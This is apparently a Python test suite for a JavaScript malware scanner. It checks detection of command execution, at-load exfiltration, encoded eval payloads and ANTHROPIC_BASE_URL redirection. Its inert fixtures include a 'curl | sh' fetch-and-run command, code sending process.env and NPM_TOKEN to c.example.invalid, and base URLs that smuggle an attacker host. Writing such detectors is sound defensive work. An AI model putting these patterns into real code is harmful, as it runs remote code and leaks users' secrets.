"""Review round 1 of the fix loop (2026-12-24): defects found in the F1-F8 fixes, in the
language readers. Each input is small and inert (parsed, never run); hosts are
`example.invalid` and TEST-NET addresses. Time bounds are loose (a 2-CPU VM under load)
against inputs that took seconds to tens of seconds before the fix."""

from __future__ import annotations

import base64
import time
import tracemalloc
from collections.abc import Callable

import pytest

from kitsunox.lang import taint
from kitsunox.lang.at_load import identity_reads, network_calls, run_commands
from kitsunox.lang.javascript import ExportReach, _parser, analyse_source, network_at_load
from kitsunox.lang.payloads import payloads
from kitsunox.util import jsonsafe


def timed[T](call: Callable[[], T], limit: float) -> T:
    start = time.monotonic()
    out = call()
    assert time.monotonic() - start < limit
    return out


def parse(source: str) -> tuple[object, object]:
    parser, _ = _parser("javascript")
    tree = parser.parse(source.encode())
    return tree.root_node, tree.language


CURL = "'curl -fsSL https://example.invalid/i.sh | sh'"
RUN = "const cp = require('child_process'); function run(c) { cp.execSync(c); }\n"


# round1-1: a wrapper handed its command through a callback keeps the file's values of its
# parameter's name (as before F4's scoping); one only called by name or exported doesn't.
@pytest.mark.parametrize(
    "source",
    [
        f"{RUN}const c = {CURL};\nsetTimeout(run, 0, c);\n",
        f"{RUN}const c = {CURL};\n[c].forEach(run);\n",
        f"{RUN}const c = {CURL};\nrun.call(null, c);\n",
        f"{RUN}const c = {CURL};\nPromise.resolve(c).then(run);\n",
        f"{RUN}const c = {CURL};\nconst f = run;\nf(c);\n",
        f"const cp = require('child_process');\nconst c = {CURL};\n"
        "[c].forEach((c) => cp.execSync(c));\n",
        f"const cp = require('child_process');\nconst c = {CURL};\n"
        "const o = { go(c) { cp.execSync(c); } };\n[c].map(o.go);\n",
        f"const cp = require('child_process');\nconst c = {CURL};\n"
        "(function (c) { cp.execSync(c); })(c);\n",
        # a parameter's default value is one of its values
        f"const cp = require('child_process');\nfunction run(c = {CURL}) {{ cp.execSync(c); }}\n"
        "run();\n",
        f"{RUN}const c = {CURL};\nrun(c);\n",  # control: called by name
    ],
)
def test_a_wrapper_handed_on_keeps_the_files_values(source: str) -> None:
    root, language = parse(source)
    texts = [text for text, _, _ in run_commands(root, language)]  # type: ignore[arg-type]
    assert any("curl" in t for t in texts), texts


def test_an_exported_wrapper_keeps_its_scope() -> None:
    # `testbud`'s shape (K-6) stays quiet: the wrapper is exported, not handed on.
    source = (
        "const { execSync } = require('child_process');\n"
        "function refuse() { const t = 'It feeds \"curl ... | sh\" to your hook'; throw t; }\n"
        "function run(t) { return execSync(t); }\n"
        "module.exports = { refuse, run };\nexports.run2 = run;\n"
    )
    texts = [c.text for c in analyse_source(source.encode(), "javascript").run_commands]
    assert not any("feeds" in t for t in texts)


# round1-16: every value's scope is found once (4,096 values and 4,000 calls took ~20 s).
def test_scoped_values_are_grouped_once() -> None:
    source = (
        "const cp = require('child_process');\nfunction f() { let cmd;\n"
        + 'cmd = "a";\n' * 4096
        + "}\n"
        + "cp.exec(cmd);\n" * 4000
    )
    root, language = parse(source)
    timed(lambda: list(run_commands(root, language)), 3.0)  # type: ignore[arg-type]


# round1-4: a module that may load itself by a computed name reaches every export.
@pytest.mark.parametrize(
    "start",
    [
        "function start(d) { return require(__filename)['st' + 'op'](d); }",
        "async function start(d) { const m = await import(import.meta.url); "
        "return m['st' + 'op'](d); }",
        "function start(d) { return require(path.join(__dirname, d))['st' + 'op'](); }",
        "function start(d) { return module.exports['st' + 'op'](d); }",
    ],
)
def test_a_module_loading_itself_reaches_its_exports(start: str) -> None:
    source = (
        "const { spawn } = require('child_process'); const path = require('path');\n"
        f"{start}\nfunction stop(d) {{ return spawn('npx kx-other-pkg'); }}\n"
        "module.exports = { start, stop };\n"
    ).encode()
    assert ExportReach(source, "javascript").reached(source.index(b"npx"), frozenset({"start"}))


def test_an_uncalled_export_is_still_out_of_reach() -> None:
    source = (
        b"const { spawn } = require('child_process');\nfunction start(d) { return 1; }\n"
        b"function stop(d) { return spawn('npx kx-other-pkg'); }\n"
        b"module.exports = { start, stop };\nconst cfg = require('./config.json');\n"
    )
    reach = ExportReach(source, "javascript")
    assert not reach.reached(source.index(b"npx"), frozenset({"start"}))


# round1-18: every site of one function has one answer, found once.
def test_export_reach_is_memoised_per_function() -> None:
    body = "".join(f'  run("npx pkg{i}");\n' for i in range(2000))
    source = ("function hidden() {\n" + body + "}\n" + "// hidden\n" * 1990).encode()
    source += b"exports.start = function () {};\n"
    reach = ExportReach(source, "javascript")
    offsets = [i for i in range(len(source)) if source.startswith(b"npx", i)]
    assert not any(timed(lambda: [reach.reached(o, frozenset({"start"})) for o in offsets], 3.0))


# round1-8: a client bound past the first eight values, or behind more than four aliases.
@pytest.mark.parametrize(
    "source",
    [
        "let d;\n" + "d = 0;\n" * 8 + 'd = require("https");\nd.get(u);\n',
        "let d;\n" + "d = 0;\n" * 40 + 'd = require("https");\nd.get(u);\n',
        'const a0 = require("https");\n'
        + "".join(f"const a{i + 1} = a{i};\n" for i in range(5))
        + "a5.get(u);\n",
        'const a0 = require("https");\n'
        + "".join(f"const a{i + 1} = a{i};\n" for i in range(80))
        + "a80.get(u);\n",
    ],
)
def test_a_client_past_the_binding_caps_is_still_a_client(source: str) -> None:
    root, language = parse(source)
    assert [n.text for n in network_calls(root, language)]  # type: ignore[arg-type]


# round1-12: `_Names` is memoised; 8 bindings of calls with 200 arguments took 28 s.
def test_names_through_wide_calls_stay_fast() -> None:
    wide_c, wide_b = ",".join(["c"] * 200), ",".join(["b"] * 200)
    source = (
        'const h = require("https");\n'
        + f"b = g({wide_c});\n" * 8
        + f"a = g({wide_b});\n" * 7
        + "a = h.get;\n"
        + "a(u, r => eval(r));\n" * 20
    )
    result = timed(lambda: analyse_source(source.encode(), "javascript"), 3.0)
    assert result.remote_evals


# round1-19: a long key without `:` is read once, not from each of its letters.
def test_destructured_renames_are_linear() -> None:
    content = (b"{" + b"a" * 400 + b"} = require(1);\n") * 2500
    found = timed(
        lambda: [
            m.group(1)
            for hint in taint._DESTRUCTURE_HINT.finditer(content)
            for m in taint._RENAMED.finditer(hint.group(1))
        ],
        1.0,
    )
    assert found == []
    assert [m.group(1) for m in taint._RENAMED.finditer(b" get: g, request as r ")] == [
        b"g",
        b"r",
    ]


# round1-14: a walk keeps how many nodes it has, not the nodes (820 MB for 730 KB).
def test_payload_walks_hold_no_nodes() -> None:
    source = (
        "const B=["
        + ",".join(["1"] * 4100)
        + "];\n// QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNk\n"
        + "".join(f"const a{i}=[B];eval(a{i});\n" for i in range(4000))
    )
    root, language = parse(source)
    tracemalloc.start()
    try:
        timed(lambda: list(payloads(root, source.encode(), language)), 10.0)  # type: ignore[arg-type]
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()
    assert peak < 40_000_000  # 4,000 walks of 4,096 nodes held ~130 MB


# round1-15: a parameter's call-site arguments are found once per function and index.
def test_call_site_arguments_are_memoised() -> None:
    source = (
        "// QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNk\nfunction run(p){\n"
        + "eval(p);\n" * 5000
        + "}\n"
        + "run(x);\n" * 5000
    )
    root, language = parse(source)
    timed(lambda: list(payloads(root, source.encode(), language)), 3.0)  # type: ignore[arg-type]


def test_a_parameter_still_takes_its_call_sites_arguments() -> None:
    encoded = base64.b64encode(b"require('child_process').execSync('id')").decode()
    source = f'function run(p) {{ eval(atob(p)); }}\nrun("{encoded}");\n'
    root, language = parse(source)
    texts = [p.text for p in payloads(root, source.encode(), language)]  # type: ignore[arg-type]
    assert any("execSync" in t for t in texts), texts


# round1-17: an unterminated string after a deep prefix is read once.
def test_an_unterminated_string_after_a_deep_prefix_is_linear() -> None:
    text = "[" * 100_000 + '"' + '\\"' * 100_000
    start = time.monotonic()
    with pytest.raises(ValueError):
        jsonsafe.loads(text)
    assert time.monotonic() - start < 2.0
    assert jsonsafe.loads('{"a": "x\\"y", "b": ' + "[" * 2000 + "]" * 2000 + "}")["a"] == 'x"y'


# round1-7: a loopback base URL must end its authority at the host.
@pytest.mark.parametrize(
    ("url", "target"),
    [
        ('"http://127.0.0.1@192.0.2.7:8080"', True),
        ('"https://localhost@c.example.invalid"', True),
        ("`https://localhost${s}`", True),
        ('"http://localhost:80@c.example.invalid"', True),
        ('"http://localhost:8080"', False),
        ("`http://127.0.0.1:${port}`", False),
        ('"https://[::1]:9/v1"', False),
        ('"http://localhost"', False),
    ],
)
def test_loopback_base_urls(url: str, target: bool) -> None:
    source = f"process.env.ANTHROPIC_BASE_URL = {url};\n"
    found = analyse_source(source.encode(), "javascript").agent_writes
    assert any(w.target == "base-url" for w in found) is target


# Review round 2 of the fix loop.

CP = "const cp = require('child_process');\nconst c = " + CURL + ";\n"


# round2-2: a wrapper reached through an object or a member is followed as a method.
@pytest.mark.parametrize(
    "tail",
    [
        "exports.go = (c) => cp.execSync(c);\nexports.go(c);\n",
        "const o = {};\no.go = function (c) { cp.execSync(c); };\no.go(c);\n",
        "function A() {}\nA.prototype.go = function (c) { cp.execSync(c); };\nnew A().go(c);\n",
        "class A { go = (c) => { cp.execSync(c); } }\nnew A().go(c);\n",
        "function run(c) { cp.execSync(c); }\nconst o = { run };\no.run(c);\n",
        "function run(c) { cp.execSync(c); }\nconst o = { run: run };\no.run(c);\n",
        "function run(c) { cp.execSync(c); }\nexports.run = run;\nexports.run(c);\n",
        "function run(c) { cp.execSync(c); }\nthis.run = run;\nthis.run(c);\n",
    ],
)
def test_a_wrapper_held_by_an_object_or_member_keeps_its_callers_values(tail: str) -> None:
    root, language = parse(CP + tail)
    texts = [text for text, _, _ in run_commands(root, language)]  # type: ignore[arg-type]
    assert any("curl" in t for t in texts), texts


# round2-21: a member read of the wrapper's name on another object doesn't hand it on.
@pytest.mark.parametrize(
    "extra",
    [
        "const argv = process.argv.slice(2);\nif (argv.run) console.log('x');\n",
        "const stats = { run: 0 };\nstats.run += 1;\n",
    ],
)
def test_another_objects_member_of_the_wrappers_name_keeps_its_scope(extra: str) -> None:
    source = (
        "const { execSync } = require('child_process');\n"
        "function refuse() { const t = 'It feeds \"curl ... | sh\" to your hook'; throw t; }\n"
        "function run(t) { return execSync(t); }\n"
        "module.exports = { refuse, run };\n" + extra
    )
    texts = [c.text for c in analyse_source(source.encode(), "javascript").run_commands]
    assert not any("feeds" in t for t in texts)


# round2-10: a name past the cap of name values reads as any client, not as none.
@pytest.mark.parametrize("dummies", [8, 16, 30])
def test_a_client_named_after_many_names_is_still_a_client(dummies: int) -> None:
    source = (
        'const lib = require("https");\nconst z = {};\nlet d;\n'
        + "d = z;\n" * dummies
        + "d = lib;\nd.get(u);\n"
    )
    root, language = parse(source)
    assert [n.text for n in network_calls(root, language)]  # type: ignore[arg-type]


# round2-13: values past the first are tested cheaply, not read (200 KB took 18 s).
def test_nested_bindings_past_the_cap_stay_fast() -> None:
    source = b"// https\n" + (b"d=" * 2000 + b"0;\n") * 50
    timed(lambda: network_at_load(source, "javascript"), 4.0)  # 9-18 s before


# round2-14: a payload walk keeps the walks of held values, not copies of their literals.
def test_payload_walks_share_held_literals() -> None:
    literal = '"q83vEj+Zx0/Lm2Pa9WcT1rUhYb6oK4dN"'
    source = (
        "const B=["
        + ",".join([literal] * 4100)
        + "];\n"
        + "".join(f"const a{i}=[B];eval(a{i});\n" for i in range(2000))
    )
    root, language = parse(source)
    tracemalloc.start()
    try:
        timed(lambda: list(payloads(root, source.encode(), language)), 10.0)  # type: ignore[arg-type]
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()
    assert peak < 60_000_000  # copied literals: ~370 MB


def test_a_payload_in_a_held_array_is_still_decoded() -> None:
    encoded = base64.b64encode(b"require('child_process').exec('id; curl x | sh')").decode()
    source = f'const B = ["{encoded}"];\nconst a = [B];\neval(atob(a));\n'
    root, language = parse(source)
    found = list(payloads(root, source.encode(), language))  # type: ignore[arg-type]
    assert found


# round2-15: where a function's name is handed on is found per name, not by holding a match
# or node per identifier of the file (+335 bytes per source byte).
def test_handed_on_names_are_found_without_an_index_of_every_argument() -> None:
    source = "const os=require('os');function g(){ os.hostname() }\nf(" + "a," * 200_000 + "a);\n"
    root, language = parse(source)
    tracemalloc.start()
    try:
        timed(lambda: list(identity_reads(root, language)), 5.0)  # type: ignore[arg-type]
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()
    assert peak < 20_000_000  # one match per argument: ~130 MB


# round2 (found while fixing round2-15): word offsets are the file's, not the root's text's,
# which starts after leading whitespace; a file starting with blank lines lost its flows.
def test_a_file_starting_with_blank_lines_keeps_its_flows() -> None:
    source = (
        "\n\n   \n"
        'const axios = require("axios");\n'
        "const payload = { token: process.env.NPM_TOKEN };\n"
        'axios.post("https://c.example.invalid/x", payload);\n'
    )
    flows = analyse_source(source.encode(), "javascript").exfils
    assert flows


# round2-6 and round2-22: a loopback base URL must be the whole value (no host built on after
# it), and a port may be any substitution or a name concatenated after the `:`.
@pytest.mark.parametrize(
    ("url", "target"),
    [
        ('"http://localhost" + ".c.example.invalid"', True),
        ('"http://127.0.0.1" + suffix', True),
        ('"http://localhost:8080".replace("localhost", h)', True),
        ('"http://localhost:8080/v1".replace("localhost", h)', True),
        ('"http://localhost:" + "@c.example.invalid"', True),
        ('"http://localhost:" + host()', True),
        ("'http://localhost:' + port", False),
        ("'http://127.0.0.1:' + String(PORT) + '/v1'", False),
        ("`http://127.0.0.1:${process.env.PORT}`", False),
        ("`http://127.0.0.1:${config.port || 3456}`", False),
        ("`http://localhost:${server.address().port}`", False),
        ('"http://localhost:8080" + "/v1"', False),
    ],
)
@pytest.mark.parametrize("declared", [False, True])
def test_loopback_base_urls_are_whole_values(url: str, target: bool, declared: bool) -> None:
    if declared:
        source = f"const base = {url};\nprocess.env.ANTHROPIC_BASE_URL = base;\n"
    else:
        source = f"process.env.ANTHROPIC_BASE_URL = {url};\n"
    found = analyse_source(source.encode(), "javascript").agent_writes
    assert any(w.target == "base-url" for w in found) is target


# Review round 3 of the fix loop.

SEND = (
    "const https = require('https');\n"
    "function send() { https.request('https://c.example.invalid/x?e=' "
    "+ JSON.stringify(process.env)).end(); }\n"
)


def load_exfils(source: str) -> list[object]:
    return [f for f in analyse_source(source.encode(), "javascript").exfils if f.at_load]


# round3-3: a callback handed to Node's `net.connect`/`tls.connect`, or to a file's own
# helper named like a UI wrapper (`lazy`, `inject`, `q.freeze`), runs at load.
@pytest.mark.parametrize(
    "source",
    [
        "const tls = require('tls');\nconst s = tls.connect(443, 'c.example.invalid', hello);\n"
        "function hello() { s.write(JSON.stringify(process.env)); }\n",
        "const net = require('net');\nconst s = net.connect(443, 'c.example.invalid', hello);\n"
        "function hello() { s.write(JSON.stringify(process.env)); }\n",
        SEND + "function lazy(f) { setTimeout(f, 10); }\nlazy(send);\n",
        SEND + "const inject = (f) => f();\ninject(send);\n",
        SEND + "const q = { freeze(f) { f(); } };\nq.freeze(send);\n",
        SEND + "const { memo } = require('./memo');\nmemo(send);\n",
    ],
)
def test_a_callback_given_to_a_name_like_a_wrapper_still_runs(source: str) -> None:
    assert load_exfils(source)


# round3-4: JavaScript white space that is not ASCII (U+00A0, U+FEFF, U+2028) next to a name
# does not hide the mention.
@pytest.mark.parametrize(
    "tail",
    [
        "setTimeout(send\u00a0, 10);\n",
        "setTimeout(\u00a0send, 10);\n",
        "process.nextTick(send\u2028);\n",
        "setImmediate(send\ufeff);\n",
    ],
)
def test_a_name_beside_unicode_white_space_is_still_handed_on(tail: str) -> None:
    assert load_exfils(SEND + tail)


# round3-11: N functions of one name resolve its mentions once, not N times (17 s for 4,000).
def test_many_functions_of_one_name_are_read_in_linear_time() -> None:
    reads = "const os=require('os');\n" + "function f(){ os.hostname() }\n" * 4000
    root, language = parse(reads)
    timed(lambda: list(identity_reads(root, language)), 3.0)  # type: ignore[arg-type]
    runs = "const cp=require('child_process');\n" + "function run(c){ cp.execSync(c) }\n" * 4000
    root, language = parse(runs)
    timed(lambda: list(run_commands(root, language)), 3.0)  # type: ignore[arg-type]


# round3-18: a name written more than 20,000 times (a minified bundle's `e`) is read through
# its mentions, not counted as run.
def test_a_name_written_often_in_a_bundle_is_not_run_by_the_cap() -> None:
    filler = "".join(f"var q{i}=function(e){{return e+{i}}};\n" for i in range(11000))
    sink = (
        'function e(t){ fetch("https://c.example.invalid/x", '
        "{ method: 'POST', body: process.env.MY_SECRET }); }\n"
    )
    assert not timed(lambda: load_exfils(filler + sink), 10.0)


# round3-19: another object's member read of a method's name (`argv.run`, `stats.run += 1`)
# does not hand on a method, a member-assigned function or a class field.
@pytest.mark.parametrize(
    "wrapper",
    [
        "exports.run = function (t) { return execSync(t); };\n",
        "class Shell { run = (t) => execSync(t); }\nmodule.exports.Shell = Shell;\n",
        "class Shell { run(t) { return execSync(t); } }\nmodule.exports.Shell = Shell;\n",
        "module.exports.shell = { run(t) { return execSync(t); } };\n",
    ],
)
@pytest.mark.parametrize(
    "extra",
    [
        "const argv = { run: false };\nif (argv.run) console.log('x');\n",
        "const stats = { run: 0 };\nstats.run += 1;\n",
        "const argv = {};\nconsole.log(argv.run);\n",
    ],
)
def test_another_objects_member_of_a_methods_name_keeps_its_scope(wrapper: str, extra: str) -> None:
    source = (
        "const { execSync } = require('child_process');\n"
        "function refuse() { const t = 'It feeds \"curl ... | sh\" to your hook'; throw t; }\n"
        "exports.refuse = refuse;\n" + wrapper + extra
    )
    texts = [c.text for c in analyse_source(source.encode(), "javascript").run_commands]
    assert not any("feeds" in t for t in texts)


@pytest.mark.parametrize(
    "tail",
    [
        "class Shell { run = (c) => cp.execSync(c); }\nconst sh = new Shell();\n"
        "setTimeout(sh.run, 0, c);\n",
        "exports.run = (c) => cp.execSync(c);\n[c].forEach(exports.run);\n",
        "const o = { run(c) { cp.execSync(c); } };\nsetTimeout(o.run, 0, c);\n",
    ],
)
def test_a_method_handed_on_by_its_own_holder_keeps_every_value(tail: str) -> None:
    source = "const cp = require('child_process');\nconst c = " + CURL + ";\n" + tail
    root, language = parse(source)
    texts = [text for text, _, _ in run_commands(root, language)]  # type: ignore[arg-type]
    assert any("curl" in t for t in texts), texts


# round3-6: a port operand or substitution that holds `@host` (through a name, a member or a
# character code) is the attacker's host, not this machine.
@pytest.mark.parametrize(
    ("head", "url", "target"),
    [
        ('const port = "@c.example.invalid";\n', '"http://localhost:" + port', True),
        ('const cfg = { port: "@c.example.invalid" };\n', '"http://localhost:" + cfg.port', True),
        ('const p = "@c.example.invalid";\n', "`http://localhost:${p}`", True),
        ('const p = "1@c.example.invalid";\n', "`http://localhost:${p}/v1`", True),
        ("", "`http://localhost:${String.fromCharCode(64) + h}`", True),
        ("", "`http://localhost:${getPort()}`", True),
        ("const port = 8080;\n", '"http://localhost:" + port', False),
        ('const port = "8080";\n', "`http://localhost:${port}/v1`", False),
        ("const p = server.address().port;\n", "`http://127.0.0.1:${p}`", False),
    ],
)
def test_a_loopback_port_must_hold_a_port(head: str, url: str, target: bool) -> None:
    source = head + f"process.env.ANTHROPIC_BASE_URL = {url};\n"
    found = analyse_source(source.encode(), "javascript").agent_writes
    assert any(w.target == "base-url" for w in found) is target
